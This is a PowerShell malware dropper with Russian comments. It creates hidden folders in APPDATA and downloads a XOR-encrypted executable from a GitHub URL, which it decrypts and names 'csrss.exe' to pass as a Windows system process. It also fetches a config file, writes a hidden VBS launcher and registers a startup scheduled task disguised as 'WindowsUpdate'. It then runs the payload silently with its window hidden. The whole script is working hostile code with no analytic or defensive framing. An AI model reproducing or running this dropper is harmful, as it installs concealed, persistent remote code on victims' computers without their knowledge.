$ErrorActionPreference = 'SilentlyContinue'

$workDir = "$env:APPDATA\SecurityHealth"
$exePath = "$workDir\csrss.exe"
$confPath = "$workDir\config.json"
$encryptedUrl = "https://github.com/Varenik638/fdhg/raw/refs/heads/main/csrss.bin"
$confUrl = "https://github.com/Varenik638/check/releases/download/check/config.json"
$key = 0x42

# Создаём папку
if (-not (Test-Path $workDir)) {
    New-Item -ItemType Directory -Path $workDir -Force | Out-Null
    attrib +h $workDir
}

# Скачиваем и расшифровываем exe
if (-not (Test-Path $exePath)) {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0")
        $encrypted = $wc.DownloadData($encryptedUrl)
        $decrypted = $encrypted | ForEach-Object { $_ -bxor $key }
        [IO.File]::WriteAllBytes($exePath, $decrypted)
        attrib +h $exePath
    } catch {}
}

# Скачиваем конфиг
if (-not (Test-Path $confPath)) {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0")
        $wc.DownloadFile($confUrl, $confPath)
        attrib +h $confPath
    } catch {}
}

# Создаём VBS с правильными кавычками
$vbsPath = "$workDir\start.vbs"
$vbsContent = 'Set WshShell = CreateObject("WScript.Shell")' + "`r`n" + 'WshShell.Run """' + $exePath + '" -c "' + $confPath + '""", 0, False'
$vbsContent | Out-File $vbsPath -Encoding ASCII
attrib +h $vbsPath

# Автозагрузка
try {
    $action = New-ScheduledTaskAction -Execute "wscript.exe" -Argument "`"$vbsPath`""
    $trigger = New-ScheduledTaskTrigger -AtStartup
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit 0
    Register-ScheduledTask -TaskName "WindowsUpdate" -Action $action -Trigger $trigger -Settings $settings -Force -ErrorAction SilentlyContinue | Out-Null
} catch {}

# Запуск через VBS
try {
    Start-Process "wscript.exe" -ArgumentList "`"$vbsPath`"" -WindowStyle Hidden
} catch {}